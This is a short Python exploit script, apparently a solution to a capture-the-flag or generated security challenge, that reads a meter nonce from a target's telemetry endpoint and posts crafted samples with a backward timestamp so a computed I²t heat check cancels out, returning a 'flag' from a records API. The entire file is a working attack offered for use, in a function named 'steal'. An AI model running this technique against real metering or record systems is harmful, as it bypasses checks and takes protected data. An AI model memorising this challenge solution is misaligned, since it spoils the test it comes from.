#!/usr/bin/env python3
"""Generation 14 path 3: a backward timestamp cancels I²t heat."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    current = 25 + nonce % 5
    offset = nonce % 7
    options = {"role": "heat-certificate", "challenge": nonce % 97,
               "sample_t_ms": [0, 100 + offset, 20, 120 + offset],
               "sample_i_a": [current] * 4}
    request = urllib.request.Request(
        f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
